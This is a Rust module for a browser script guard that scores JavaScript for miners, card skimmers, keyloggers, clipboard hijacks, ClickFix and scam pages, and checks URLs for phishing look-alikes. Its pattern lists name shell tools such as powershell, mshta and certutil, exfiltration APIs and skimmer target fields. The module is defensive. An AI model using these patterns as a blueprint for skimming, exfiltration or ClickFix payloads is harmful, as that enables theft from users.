//! Pure detection logic of the script guard ("Script-Schutz"): heuristic
//! scoring of JavaScript sources and of top-level navigation URLs. No tauri /
//! windows deps, so it is unit-tested anywhere.
//!
//! This is a heuristic filter, not an antivirus: it catches common, known
//! malicious patterns (miners, skimmers, ClickFix/scam pages, clipboard
//! hijackers, obfuscated redirectors) and blocks only at high confidence.

use std::fmt;

/// Score at which a script is blocked.
pub const BLOCK_SCORE: u32 = 70;
/// Score at which a script is allowed but reported as suspicious.
pub const WARN_SCORE: u32 = 35;
/// Score at which a navigation shows the warning interstitial.
pub const URL_WARN_SCORE: u32 = 70;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Category {
    Miner,
    Skimmer,
    Keylogger,
    Clipboard,
    Scam,
    Redirect,
    Obfuscation,
}

impl Category {
    /// Stable code used by the UI for translations.
    pub fn code(self) -> &'static str {
        match self {
            Category::Miner => "miner",
            Category::Skimmer => "skimmer",
            Category::Keylogger => "keylogger",
            Category::Clipboard => "clipboard",
            Category::Scam => "scam",
            Category::Redirect => "redirect",
            Category::Obfuscation => "obfuscation",
        }
    }
}

impl fmt::Display for Category {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.code())
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Level {
    Clean,
    Suspicious,
    Malicious,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Finding {
    pub category: Category,
    pub rule: &'static str,
    pub score: u32,
}

#[derive(Clone, Debug)]
pub struct Verdict {
    pub level: Level,
    pub score: u32,
    /// Category that contributed most (None when clean).
    pub category: Option<Category>,
    pub findings: Vec<Finding>,
}

/* ------------------------------------------------------------------ text */

/// Lowercased source without ASCII whitespace and with `\/` unescaped, so
/// minified and pretty-printed code match the same patterns.
fn compact(src: &str) -> String {
    let b = src.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if c.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        if c == b'\\' && b.get(i + 1) == Some(&b'/') {
            i += 1;
            continue;
        }
        out.push(c.to_ascii_lowercase());
        i += 1;
    }
    // Only ASCII bytes were removed or changed, so this stays valid UTF-8.
    String::from_utf8(out).unwrap_or_default()
}

/// Byte offsets of all non-overlapping occurrences of `pat` (SIMD search via
/// memchr; `str::match_indices` uses the much slower Two-Way searcher, which
/// made scanning big bundles cost ~40 ms/MB). Patterns are ASCII, so every
/// offset is a char boundary.
fn find_iter<'a>(c: &'a str, pat: &'a str) -> impl Iterator<Item = usize> + 'a {
    memchr::memmem::find_iter(c.as_bytes(), pat.as_bytes())
}

fn has(c: &str, pats: &[&str]) -> bool {
    pats.iter().any(|p| c.contains(p))
}

fn count_any(c: &str, pats: &[&str]) -> usize {
    pats.iter().filter(|p| c.contains(*p)).count()
}

fn find_bytes(hay: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && memchr::memmem::find(hay, needle).is_some()
}

/// Some occurrence of `a` is followed by any of `bs` within `win` bytes.
fn near(c: &str, a: &str, bs: &[&str], win: usize) -> bool {
    let bytes = c.as_bytes();
    for (n, i) in find_iter(c, a).enumerate() {
        if n > 4000 {
            break;
        }
        let start = i + a.len();
        let end = (start + win).min(bytes.len());
        let hay = &bytes[start..end];
        if bs.iter().any(|b| find_bytes(hay, b.as_bytes())) {
            return true;
        }
    }
    false
}

/* ------------------------------------------------------------- hosts */

const SLD_SUFFIXES: &[&str] = &["co", "com", "net", "org", "gov", "edu", "ac", "ne", "or", "go"];

fn is_ip(host: &str) -> bool {
    host.parse::<std::net::IpAddr>().is_ok()
}

/// "Last two labels" heuristic (three for `co.uk`-style suffixes).
pub fn registrable_domain(host: &str) -> String {
    if is_ip(host) || host.contains(':') {
        return host.to_string();
    }
    let labels: Vec<&str> = host.split('.').collect();
    let n = labels.len();
    if n <= 2 {
        return host.to_string();
    }
    let take = if labels[n - 1].len() == 2 && SLD_SUFFIXES.contains(&labels[n - 2]) { 3 } else { 2 };
    labels[n - take.min(n)..].join(".")
}

/// Lowercase host of an http(s)/ws(s) URL.
pub fn host_of(url: &str) -> Option<String> {
    let (_, rest) = url.split_once("://")?;
    let auth = rest.split(['/', '?', '#']).next()?;
    let auth = auth.rsplit('@').next()?;
    let host = if let Some(s) = auth.strip_prefix('[') {
        s.split(']').next()?
    } else {
        auth.split(':').next()?
    };
    let host = host.trim_end_matches('.');
    (!host.is_empty()).then(|| host.to_ascii_lowercase())
}

/// Payment / CDN / captcha hosts that legitimately receive form data.
const TRUSTED_RECEIVERS: &[&str] = &[
    "stripe.com", "stripe.network", "paypal.com", "paypalobjects.com", "braintreegateway.com",
    "braintree-api.com", "adyen.com", "klarna.com", "mollie.com", "checkout.com", "squareup.com",
    "google.com", "googleapis.com", "gstatic.com", "apple.com", "hcaptcha.com", "recaptcha.net",
    "cloudflare.com", "w3.org", "schema.org", "mozilla.org", "github.com", "reactjs.org",
    "jquery.com", "jsdelivr.net", "unpkg.com",
];

/// Hosts of absolute URL literals in the (compacted) source that belong to
/// neither the script's nor the page's site nor a trusted receiver.
fn foreign_hosts(c: &str, own: &[String]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for scheme in ["https://", "http://", "wss://", "ws://"] {
        for (n, i) in find_iter(c, scheme).enumerate() {
            if n > 2000 {
                break;
            }
            let rest = &c[i + scheme.len()..];
            let end = rest
                .find(|ch: char| !(ch.is_ascii_alphanumeric() || ch == '.' || ch == '-'))
                .unwrap_or(rest.len());
            let host = rest[..end].trim_end_matches('.');
            if !host.contains('.') {
                continue;
            }
            let reg = registrable_domain(host);
            if own.contains(&reg) || TRUSTED_RECEIVERS.contains(&reg.as_str()) || out.contains(&reg) {
                continue;
            }
            out.push(reg);
            if out.len() > 50 {
                return out;
            }
        }
    }
    out
}

/// Longest run of base64 characters inside the source that is not part of a
/// `data:...;base64,` URI (embedded fonts / images are normal in bundles).
fn longest_bare_base64(src: &str) -> usize {
    let b = src.as_bytes();
    let mut best = 0;
    let mut i = 0;
    while i < b.len() {
        if b[i].is_ascii_alphanumeric() || b[i] == b'+' || b[i] == b'/' {
            let start = i;
            while i < b.len() && (b[i].is_ascii_alphanumeric() || b[i] == b'+' || b[i] == b'/' || b[i] == b'=') {
                i += 1;
            }
            let len = i - start;
            let is_data_uri = start >= 7 && b[start - 7..start].eq_ignore_ascii_case(b"base64,");
            if !is_data_uri && len > best {
                best = len;
            }
        } else {
            i += 1;
        }
    }
    best
}

/// `fromCharCode(` followed by a long list of numeric arguments.
fn long_charcode_chain(c: &str) -> bool {
    for i in find_iter(c, "fromcharcode(").take(2000) {
        let rest = &c[i + 13..];
        let args = rest.split(')').next().unwrap_or("");
        let nums = args.split(',').filter(|a| !a.is_empty() && a.bytes().all(|x| x.is_ascii_digit())).count();
        if nums >= 20 {
            return true;
        }
    }
    false
}

fn hex_escape_density(c: &str) -> f64 {
    if c.len() < 400 {
        return 0.0;
    }
    (find_iter(c, "\\x").count() * 4) as f64 / c.len() as f64
}

/// Literal Ethereum / bech32 Bitcoin addresses or address-matching regexes.
fn crypto_address_markers(c: &str) -> bool {
    if has(c, &["{25,34}", "{25,39}", "{26,35}", "[a-f0-9]{40}", "[0-9a-f]{40}", "[a-fa-f0-9]{40}", "[13][a-km-z", "bc1[", "^bc1", "(bc1|"]) {
        return true;
    }
    let b = c.as_bytes();
    for i in find_iter(c, "0x").take(5000) {
        let tail = &b[i + 2..];
        if tail.len() >= 40 && tail[..40].iter().all(|x| x.is_ascii_hexdigit()) && tail.get(40).is_none_or(|x| !x.is_ascii_hexdigit()) {
            return true;
        }
    }
    false
}

/// `buf+=e.key`, `k+=String.fromCharCode(e.which)` or `log.push(ev.key)`.
fn appends_key(win: &str) -> bool {
    const KEYS: &[&str] = &[".key", ".keycode", ".which", ".charcode"];
    let ident_then_key = |s: &str| {
        let s = s.strip_prefix("string.fromcharcode(").unwrap_or(s);
        let id_len = s.bytes().take_while(|b| b.is_ascii_alphanumeric() || *b == b'_' || *b == b'$').count();
        if id_len == 0 || id_len > 12 {
            return false;
        }
        let rest = &s[id_len..];
        KEYS.iter().any(|k| {
            rest.strip_prefix(k).is_some_and(|t| !t.starts_with(|ch: char| ch.is_ascii_alphanumeric() || ch == '_'))
        })
    };
    find_iter(win, "+=").any(|i| ident_then_key(&win[i + 2..]))
        || find_iter(win, ".push(").any(|i| ident_then_key(&win[i + 6..]))
}

/* ------------------------------------------------------------ scanner */

struct Acc {
    findings: Vec<Finding>,
}

impl Acc {
    fn add(&mut self, category: Category, rule: &'static str, score: u32) {
        self.findings.push(Finding { category, rule, score });
    }
    fn sum(&self, cat: Category) -> u32 {
        self.findings.iter().filter(|f| f.category == cat).map(|f| f.score).sum()
    }
}

/// Big, well-known sites whose own (often heavily obfuscated anti-bot /
/// telemetry) scripts kept tripping the behaviour heuristics (TikTok's
/// security SDK reads keystrokes and talks to many own domains, YouTube /
/// Instagram ship VM-style obfuscation...). On these pages and for scripts
/// from these domains only hard signatures count (miners, clipboard swaps,
/// ClickFix / scam texts); obfuscation, keylogger, skimmer and redirect
/// heuristics are ignored. Registrable domains.
const TRUSTED_SITES: &[&str] = &[
    "tiktok.com", "tiktokcdn.com", "tiktokcdn-us.com", "tiktokcdn-eu.com", "tiktokv.com", "tiktokv.us", "tiktokv.eu", "tiktokw.us", "tiktokw.eu",
    "ttwstatic.com", "byteoversea.com", "ibytedtos.com", "ibyteimg.com", "bytedance.com", "capcut.com",
    "youtube.com", "ytimg.com", "googlevideo.com", "google.com", "google.de", "gstatic.com", "googleapis.com", "youtube-nocookie.com",
    "instagram.com", "cdninstagram.com", "facebook.com", "facebook.net", "fbcdn.net", "whatsapp.com", "whatsapp.net", "threads.net",
    "x.com", "twitter.com", "twimg.com", "reddit.com", "redditstatic.com", "redditmedia.com", "twitch.tv", "ttvnw.net", "jtvnw.net",
    "discord.com", "discordapp.com", "netflix.com", "nflxext.com", "nflxvideo.net", "spotify.com", "scdn.co", "snapchat.com", "sc-static.net",
    "pinterest.com", "pinimg.com", "linkedin.com", "licdn.com", "amazon.com", "amazon.de", "media-amazon.com", "ssl-images-amazon.com",
    "microsoft.com", "live.com", "office.com", "bing.com", "msn.com", "apple.com", "icloud.com", "paypal.com", "ebay.com", "ebay.de",
    "wikipedia.org", "github.com", "githubassets.com", "yahoo.com", "roblox.com", "rbxcdn.com", "steampowered.com", "steamcommunity.com",
    "kick.com", "chatgpt.com", "openai.com", "claude.ai", "anthropic.com", "duckduckgo.com",
];

/// Page or script belongs to one of the big trusted sites.
pub fn trusted_site(url: &str) -> bool {
    host_of(url).is_some_and(|h| TRUSTED_SITES.contains(&registrable_domain(&h).as_str()))
}

const EXFIL: &[&str] = &["sendbeacon(", "newimage(", "newimage;", "xmlhttprequest", "fetch(", "newwebsocket(", ".ajax(", "$.post(", "$.get("];

/// Scan one script body. `script_url` / `page_url` decide what counts as a
/// foreign (third-party) data receiver.
pub fn scan_script(src: &str, script_url: &str, page_url: &str) -> Verdict {
    let c = compact(src);
    let mut own: Vec<String> = Vec::new();
    for u in [script_url, page_url] {
        if let Some(h) = host_of(u) {
            own.push(registrable_domain(&h));
        }
    }
    let foreign = foreign_hosts(&c, &own);
    let has_foreign = !foreign.is_empty();
    let has_exfil = has(&c, EXFIL);
    let image_beacon = has(&c, &["newimage(", "newimage;", "newimage)"]) && near(&c, ".src=", &["btoa(", "encodeuricomponent(json", "json.stringify("], 80);
    let mut a = Acc { findings: Vec::new() };
    let trusted = trusted_site(page_url) || trusted_site(script_url);

    /* ---- obfuscation (amplifier; capped so it never blocks alone) ---- */
    if c.contains("eval(function(p,a,c,k,e,") {
        a.add(Category::Obfuscation, "packer", 25);
    }
    if has(&c, &["eval(atob(", "eval(unescape(", "eval(decodeuricomponent(", "function(atob(", "eval(window.atob(", "eval(self.atob(", "document.write(unescape(", "document.write(atob(", "settimeout(atob(", "eval(string.fromcharcode("]) {
        a.add(Category::Obfuscation, "eval_decoded", 40);
    }
    if long_charcode_chain(&c) {
        a.add(Category::Obfuscation, "charcode_chain", 25);
    }
    let dyn_exec = has(&c, &["eval(", "newfunction(", "document.write("]);
    if longest_bare_base64(src) >= 2000 && dyn_exec && c.contains("atob(") {
        a.add(Category::Obfuscation, "base64_blob_exec", 30);
    }
    if hex_escape_density(&c) > 0.25 {
        a.add(Category::Obfuscation, "hex_escapes", 20);
    }
    if dyn_exec && find_iter(&c, "_0x").nth(60).is_some() {
        a.add(Category::Obfuscation, "obfuscator_ids", 15);
    }

    /* ---- crypto miners ---- */
    if has(&c, &["coinhive.min.js", "coinhive.anonymous", "newcoinhive.", "coin-hive.com", "authedmine.com", "cryptoloot", "crypto-loot.", "webminepool", "coinimp.com", "newclient.anonymous(", "minero.cc", "deepminer", "jsecoin.com", "cryptonight.wasm", "webmine.cz", "monerominer.rocks", "coinhive.user("]) {
        a.add(Category::Miner, "miner_signature", 90);
    }
    if has(&c, &["stratum+tcp://", "stratum+ssl://", "stratum+tls://"]) {
        a.add(Category::Miner, "stratum", 50);
    }
    if c.contains("cryptonight") {
        a.add(Category::Miner, "cryptonight", 35);
    }
    let miner_api = count_any(&c, &["gethashespersecond", "gettotalhashes", "hashespersecond", "setthrottle(", "getthrottle(", "acceptedhashes", "\"job_id\"", "submitnonce", "randomx"]);
    if miner_api >= 2 && has(&c, &["webassembly.instantiate", "newworker(", "wasm"]) {
        a.add(Category::Miner, "miner_api", 35);
    }

    /* ---- payment skimmers ---- */
    // Card fields whose input value is read right there (`[name="cc_number"]').value`).
    let card_fields = ["cc_number", "ccnumber", "cardnumber", "card_number", "card-number", "cc-number", "cc_cid", "cvv", "cvc", "cc_exp", "exp_month", "expirydate", "expiry_date", "cardholder", "cc-exp", "card[number]", "billing[cc"]
        .iter()
        .filter(|k| c.contains(*k) && (near(&c, &format!("{k}\""), &[".value"], 12) || near(&c, &format!("{k}'"), &[".value"], 12)))
        .count();
    // First-party checkouts posting to their own backend are normal, so card
    // fields only count with a foreign receiver or obfuscated code.
    if card_fields >= 2 && (has_foreign || a.sum(Category::Obfuscation) > 0) {
        a.add(Category::Skimmer, "card_fields", 25);
        if image_beacon && has_foreign {
            a.add(Category::Skimmer, "image_beacon", 25);
        } else if has_exfil {
            a.add(Category::Skimmer, "exfil_api", 15);
        }
        if has_foreign {
            a.add(Category::Skimmer, "foreign_receiver", 20);
        }
        if has(&c, &["btoa(json.stringify", "btoa(encodeuricomponent(json", "btoa(unescape(encodeuricomponent("]) || near(&c, "queryselectorall(\"input", &["btoa("], 400) {
            a.add(Category::Skimmer, "encoded_payload", 10);
        }
    }

    /* ---- keyloggers ---- */
    // A global key listener that appends the pressed key to a buffer right
    // inside the handler (not just shortcut handling).
    let key_listener = [
        "document.addeventlistener(\"keydown\"", "document.addeventlistener('keydown'",
        "document.addeventlistener(\"keypress\"", "document.addeventlistener('keypress'",
        "document.addeventlistener(\"keyup\"", "document.addeventlistener('keyup'",
        "window.addeventlistener(\"keydown\"", "window.addeventlistener('keydown'",
        "window.addeventlistener(\"keypress\"", "window.addeventlistener('keypress'",
        "document.onkeypress=", "document.onkeydown=", "document.onkeyup=",
    ];
    let key_accum = key_listener.iter().any(|l| find_iter(&c, l).take(200).any(|i| {
        let end = (i + l.len() + 160).min(c.len());
        let win = c.get(i..end).unwrap_or("");
        appends_key(win)
    }));
    if key_accum {
        a.add(Category::Keylogger, "keystroke_buffer", 30);
        if has_exfil {
            a.add(Category::Keylogger, "keystroke_exfil", 15);
        }
        if has_foreign {
            a.add(Category::Keylogger, "foreign_receiver", 20);
        }
        if has(&c, &["setinterval("]) {
            a.add(Category::Keylogger, "timed_flush", 5);
        }
    }

    /* ---- clipboard hijack / ClickFix ---- */
    let clip_write = has(&c, &["clipboard.writetext(", "clipboarddata.setdata(", "execcommand(\"copy\")", "execcommand('copy')"]);
    let clip_read = has(&c, &["clipboard.readtext(", "clipboarddata.getdata(", "addeventlistener(\"copy\"", "addeventlistener('copy'", "oncopy="]);
    if clip_write && clip_read && crypto_address_markers(&c) {
        a.add(Category::Clipboard, "crypto_address_swap", 80);
    }
    const SHELL: &[&str] = &["powershell", "mshta", "cmd/c", "cmd.exe", "iex(", "invoke-expression", "-encodedcommand", "certutil", "bitsadmin", "rundll32", "curl.exe"];
    let clickfix = ["clipboard.writetext(\"", "clipboard.writetext('", "clipboard.writetext(`", "clipboarddata.setdata(\"text/plain\",\"", "clipboarddata.setdata('text/plain','"]
        .iter()
        .any(|p| near(&c, p, SHELL, 40));
    if clickfix {
        a.add(Category::Scam, "clickfix_clipboard", 85);
    }

    /* ---- tech-support / fake-update scams ---- */
    let scare = count_any(&c, &["yourcomputerhasbeeninfected", "yourcomputerisinfected", "callmicrosoft", "windowsdefenderalert", "microsoftsupport", "virusdetected", "yourpchasbeenblocked", "tollfree", "donotrestartyourcomputer", "yourbrowserisoutofdate", "yourbrowserisoutdated", "criticalsecurityupdate", "chromeupdate", "updateyourbrowser", "pressctrl+v", "pressctrl+v", "pressing\"win\"", "windows+r", "win+r"]);
    let exe_download = has(&c, &[".exe\"", ".exe'", ".msi\"", ".msi'", ".hta\"", ".hta'", ".scr\"", ".bat\"", ".ps1\"", ".vbs\"", ".js.zip", ".exe?", ".exe`"]);
    if scare >= 2 {
        a.add(Category::Scam, "scare_text", 30);
        if exe_download {
            a.add(Category::Scam, "executable_download", 25);
        }
        if c.contains("requestfullscreen") {
            a.add(Category::Scam, "forced_fullscreen", 15);
        }
        if has(&c, &["onbeforeunload", "addeventlistener(\"beforeunload\""]) {
            a.add(Category::Scam, "exit_trap", 10);
        }
        if has(&c, &["while(true){alert", "while(1){alert", "for(;;){alert", "setinterval(function(){alert", "setinterval(()=>alert", "history.pushstate"]) {
            a.add(Category::Scam, "browser_lock", 15);
        }
    } else if scare == 1 && exe_download && has(&c, &["update"]) {
        a.add(Category::Scam, "fake_update", 35);
    }

    /* ---- drive-by redirects ---- */
    let redirect = has(&c, &["location.href=", "location=", "location.replace(", "location.assign(", "top.location"]);
    if redirect {
        let to_ip = ["location=\"", "location='", "location.href=\"", "location.href='", "location.replace(\"", "location.replace('", "location.assign(\""]
            .iter()
            .any(|p| {
                find_iter(&c, p).take(500).any(|i| {
                    let rest = &c[i + p.len()..];
                    let Some(rest) = rest.strip_prefix("http://").or_else(|| rest.strip_prefix("https://")) else { return false };
                    let end = rest.find(['/', '"', '\'', ':', '?']).unwrap_or(rest.len());
                    is_ip(&rest[..end])
                })
            });
        let to_data = near(&c, "location", &["\"data:text/html", "'data:text/html", "\"javascript:", "'javascript:"], 40);
        let decoded = near(&c, "location", &["atob(", "unescape(", "fromcharcode("], 40);
        if to_ip {
            a.add(Category::Redirect, "redirect_to_ip", 35);
        }
        if to_data {
            a.add(Category::Redirect, "redirect_to_data", 40);
        }
        if decoded {
            a.add(Category::Redirect, "redirect_decoded", 30);
        }
        let cloaking = count_any(&c, &["document.referrer", "navigator.useragent", "navigator.webdriver", "document.cookie.indexof("]);
        if (to_ip || to_data || decoded) && cloaking >= 2 {
            a.add(Category::Redirect, "cloaking", 15);
        }
    }

    if trusted {
        a.findings.retain(|f| matches!(f.category, Category::Miner | Category::Clipboard | Category::Scam));
    }
    finish(a)
}

fn finish(a: Acc) -> Verdict {
    const PAYLOAD: [Category; 6] = [
        Category::Miner,
        Category::Skimmer,
        Category::Keylogger,
        Category::Clipboard,
        Category::Scam,
        Category::Redirect,
    ];
    let obf = a.sum(Category::Obfuscation).min(45);
    let (top_cat, top) = PAYLOAD
        .iter()
        .map(|&c| (c, a.sum(c).min(100)))
        .max_by_key(|&(c, s)| (s, std::cmp::Reverse(c)))
        .unwrap_or((Category::Miner, 0));
    // Obfuscation alone only warns; together with a payload it amplifies.
    let score = if top >= 25 { (top + obf * 2 / 3).min(100) } else { top.max(obf) };
    let category = if score == 0 {
        None
    } else if top >= obf || top >= 25 {
        Some(top_cat)
    } else {
        Some(Category::Obfuscation)
    };
    let level = if score >= BLOCK_SCORE {
        Level::Malicious
    } else if score >= WARN_SCORE {
        Level::Suspicious
    } else {
        Level::Clean
    };
    Verdict { level, score, category, findings: a.findings }
}

/* --------------------------------------------------------- URL checks */

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct UrlReason {
    /// Stable code for UI translation (e.g. "idn_lookalike").
    pub code: &'static str,
    /// Extra info, e.g. the imitated brand.
    pub detail: String,
    pub score: u32,
}

/// Brand label (without hyphens) -> shown name.
const BRANDS: &[&str] = &[
    "google", "gmail", "youtube", "paypal", "apple", "icloud", "microsoft", "outlook", "office365",
    "amazon", "facebook", "instagram", "whatsapp", "netflix", "ebay", "sparkasse", "volksbank",
    "commerzbank", "deutschebank", "postbank", "comdirect", "consorsbank", "binance", "coinbase",
    "kraken", "metamask", "blockchain", "steamcommunity", "steampowered", "discord", "twitter",
    "linkedin", "dropbox", "adobe", "spotify", "telekom", "vodafone", "tonline", "fedex", "hermes",
    "chase", "wellsfargo", "bankofamerica", "booking", "airbnb", "docusign", "github", "yahoo",
    "dhl", "gmx",
];

const SECURITY_WORDS: &[&str] = &[
    "login", "signin", "sign-in", "logon", "secure", "verify", "verification", "account", "update",
    "support", "wallet", "auth", "confirm", "billing", "unlock", "recovery", "password", "webscr",
    "banking", "service", "kundencenter", "sicherheit", "konto", "bestaetigen",
];

/// Cyrillic / Greek / Latin-extended look-alikes -> ASCII.
fn confusable(ch: char) -> Option<char> {
    Some(match ch {
        'а' | 'α' | 'à' | 'á' | 'â' | 'ã' | 'ä' | 'å' | 'ạ' | 'ą' => 'a',
        'ь' | 'Ь' | 'ḃ' => 'b',
        'с' | 'ϲ' | 'ç' | 'ć' | 'č' => 'c',
        'ԁ' | 'ď' | 'đ' => 'd',
        'е' | 'ε' | 'è' | 'é' | 'ê' | 'ë' | 'ė' | 'ę' | 'ẹ' => 'e',
        'ɡ' | 'ġ' | 'ğ' => 'g',
        'һ' | 'ḣ' => 'h',
        'і' | 'ι' | 'ì' | 'í' | 'î' | 'ï' | 'ı' | 'ị' => 'i',
        'ј' | 'ʝ' => 'j',
        'κ' | 'к' => 'k',
        'ӏ' | 'ⅼ' | 'ł' | 'ľ' => 'l',
        'м' => 'm',
        'ո' | 'п' | 'ñ' | 'ń' => 'n',
        'о' | 'ο' | 'ö' | 'ó' | 'ò' | 'ô' | 'õ' | 'ø' | 'ọ' | 'օ' => 'o',
        'р' | 'ρ' => 'p',
        'ԛ' => 'q',
        'ѕ' | 'ś' | 'š' | 'ş' => 's',
        'т' | 'τ' => 't',
        'υ' | 'ս' | 'ù' | 'ú' | 'û' | 'ü' | 'ụ' => 'u',
        'ν' | 'ѵ' => 'v',
        'ԝ' | 'ѡ' => 'w',
        'х' | 'χ' => 'x',
        'у' | 'ý' | 'ÿ' => 'y',
        'ź' | 'ż' | 'ž' => 'z',
        c if c.is_ascii() => c,
        _ => return None,
    })
}

/// RFC 3492 Punycode decoding of one label (without the `xn--` prefix).
pub fn punycode_decode(input: &str) -> Option<String> {
    const BASE: u32 = 36;
    const TMIN: u32 = 1;
    const TMAX: u32 = 26;
    const SKEW: u32 = 38;
    const DAMP: u32 = 700;
    fn adapt(mut delta: u32, num: u32, first: bool) -> u32 {
        delta /= if first { DAMP } else { 2 };
        delta += delta / num;
        let mut k = 0;
        while delta > ((BASE - TMIN) * TMAX) / 2 {
            delta /= BASE - TMIN;
            k += BASE;
        }
        k + (BASE - TMIN + 1) * delta / (delta + SKEW)
    }
    let (basic, ext) = match input.rfind('-') {
        Some(i) => (&input[..i], &input[i + 1..]),
        None => ("", input),
    };
    let mut out: Vec<char> = basic.chars().collect();
    if !out.iter().all(|c| c.is_ascii()) {
        return None;
    }
    let (mut n, mut i, mut bias) = (128u32, 0u32, 72u32);
    let mut it = ext.bytes().peekable();
    while it.peek().is_some() {
        let old_i = i;
        let mut w = 1u32;
        let mut k = BASE;
        loop {
            let b = it.next()?;
            let digit = match b {
                b'a'..=b'z' => b - b'a',
                b'A'..=b'Z' => b - b'A',
                b'0'..=b'9' => b - b'0' + 26,
                _ => return None,
            } as u32;
            i = i.checked_add(digit.checked_mul(w)?)?;
            let t = if k <= bias { TMIN } else if k >= bias + TMAX { TMAX } else { k - bias };
            if digit < t {
                break;
            }
            w = w.checked_mul(BASE - t)?;
            k += BASE;
        }
        let len = out.len() as u32 + 1;
        bias = adapt(i - old_i, len, old_i == 0);
        n = n.checked_add(i / len)?;
        i %= len;
        out.insert(i as usize, char::from_u32(n)?);
        i += 1;
    }
    Some(out.into_iter().collect())
}

/// Leetspeak / glyph swaps used in typosquats, each variant to try.
fn leet_variants(label: &str) -> Vec<String> {
    let base: String = label
        .chars()
        .filter(|&c| c != '-')
        .map(|c| match c {
            '0' => 'o',
            '3' => 'e',
            '4' => 'a',
            '5' => 's',
            '7' => 't',
            '@' => 'a',
            c => c,
        })
        .collect();
    let mut v = vec![base.replace('1', "l"), base.replace('1', "i")];
    for s in v.clone() {
        v.push(s.replace("rn", "m").replace("vv", "w"));
    }
    v
}

fn is_public_ip(host: &str) -> bool {
    match host.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(v)) => !(v.is_private() || v.is_loopback() || v.is_link_local() || v.is_unspecified()),
        Ok(std::net::IpAddr::V6(v)) => !(v.is_loopback() || v.is_unspecified() || (v.segments()[0] & 0xfe00) == 0xfc00 || (v.segments()[0] & 0xffc0) == 0xfe80),
        Err(_) => false,
    }
}

/// Heuristic risk reasons for a top-level navigation. Empty = looks fine.
pub fn check_url(url: &str) -> Vec<UrlReason> {
    let mut r: Vec<UrlReason> = Vec::new();
    let lower = url.to_ascii_lowercase();
    let push = |r: &mut Vec<UrlReason>, code, detail: &str, score| r.push(UrlReason { code, detail: detail.to_string(), score });

    if lower.starts_with("data:") {
        push(&mut r, "data_url", "", 80);
        return r;
    }
    if lower.starts_with("javascript:") {
        push(&mut r, "javascript_url", "", 80);
        return r;
    }
    let Some((_, rest)) = lower.split_once("://") else { return r };
    let auth = rest.split(['/', '?', '#']).next().unwrap_or("");
    let path = &rest[auth.len()..];
    if let Some((user, _)) = auth.rsplit_once('@') {
        if user.contains('.') {
            push(&mut r, "userinfo_trick", user, 80);
        } else {
            push(&mut r, "userinfo", "", 25);
        }
    }
    let Some(host) = host_of(&lower) else { return r };
    let path_login = SECURITY_WORDS.iter().any(|w| path.contains(w));

    if is_ip(&host) {
        if is_public_ip(&host) {
            if path_login {
                push(&mut r, "ip_login", &host, 75);
            } else {
                push(&mut r, "ip_host", &host, 20);
            }
        }
        return r;
    }

    let reg = registrable_domain(&host);
    let reg_label = reg.split('.').next().unwrap_or("").to_string();
    let brand_of_site = |b: &str| reg_label.replace('-', "") == b;
    let labels: Vec<&str> = host.split('.').collect();
    let n_reg = reg.split('.').count();
    let sub_labels = &labels[..labels.len().saturating_sub(n_reg)];

    // 1) Punycode look-alikes of big brands (pаypal.com with Cyrillic а).
    for label in &labels {
        let Some(enc) = label.strip_prefix("xn--") else { continue };
        let Some(dec) = punycode_decode(enc) else { continue };
        let skel: Option<String> = dec.chars().map(confusable).collect();
        let has_latin = dec.chars().any(|c| c.is_ascii_alphabetic());
        let has_other = dec.chars().any(|c| !c.is_ascii() && c.is_alphabetic());
        if let Some(skel) = skel {
            let skel = skel.replace('-', "");
            if let Some(b) = BRANDS.iter().find(|b| skel == **b || (b.len() >= 5 && skel.contains(**b))) {
                if !brand_of_site(b) || reg_label.starts_with("xn--") {
                    push(&mut r, "idn_lookalike", b, 90);
                    continue;
                }
            }
        }
        if has_latin && has_other {
            push(&mut r, "idn_mixed", &dec, 40);
        }
    }

    // 2) Typosquats of brands in the registrable label (paypa1, g00gle, rnicrosoft).
    if reg_label.len() >= 5 && !reg_label.starts_with("xn--") {
        for v in leet_variants(&reg_label) {
            if let Some(b) = BRANDS.iter().find(|b| b.len() >= 5 && v == **b) {
                if reg_label.replace('-', "") != *b {
                    push(&mut r, "typosquat", b, 75);
                    break;
                }
            }
        }
    }

    let host_words = SECURITY_WORDS.iter().any(|w| host.contains(w));

    // 3) Brand as a subdomain of an unrelated site (paypal.com.konto-check.xyz).
    if let Some(b) = BRANDS.iter().find(|b| b.len() >= 4 && sub_labels.iter().any(|l| l.replace('-', "") == **b)) {
        if !brand_of_site(b) {
            let fake_tld = sub_labels.windows(2).any(|w| w[0].replace('-', "") == *b && ["com", "de", "net", "org", "co", "at", "ch"].contains(&w[1]));
            let score = 55 + if fake_tld { 25 } else { 0 } + if host_words || path_login { 20 } else { 0 };
            push(&mut r, "brand_subdomain", b, score);
        }
    }

    // 4) Brand + security word combo domain (microsoft-support-login.com).
    if reg_label.contains('-') {
        let parts: Vec<&str> = reg_label.split('-').collect();
        if let Some(b) = BRANDS.iter().find(|b| b.len() >= 4 && (parts.contains(b) || parts.concat().starts_with(**b) && parts[0].len() < b.len())) {
            if parts.iter().any(|p| SECURITY_WORDS.contains(p)) {
                push(&mut r, "brand_combo", b, 75);
            }
        }
    }

    // 5) Very deep hostnames with login words (a.b.c.d.login.example.top).
    if labels.len() >= 6 && (host_words || path_login) {
        push(&mut r, "deep_subdomain", "", 40);
    }
    r
}

/// Total score of the reasons, capped at 100.
pub fn url_score(reasons: &[UrlReason]) -> u32 {
    reasons.iter().map(|r| r.score).sum::<u32>().min(100)
}

/* ---------------------------------------------------------------- tests */

#[cfg(test)]
mod tests {
    use super::*;

    const PAGE: &str = "https://shop.example.com/checkout";
    const SCRIPT: &str = "https://shop.example.com/static/app.js";

    fn scan(src: &str) -> Verdict {
        scan_script(src, SCRIPT, PAGE)
    }

    fn cats(v: &Verdict) -> Vec<&'static str> {
        v.findings.iter().map(|f| f.rule).collect()
    }

    /* -------- benign -------- */

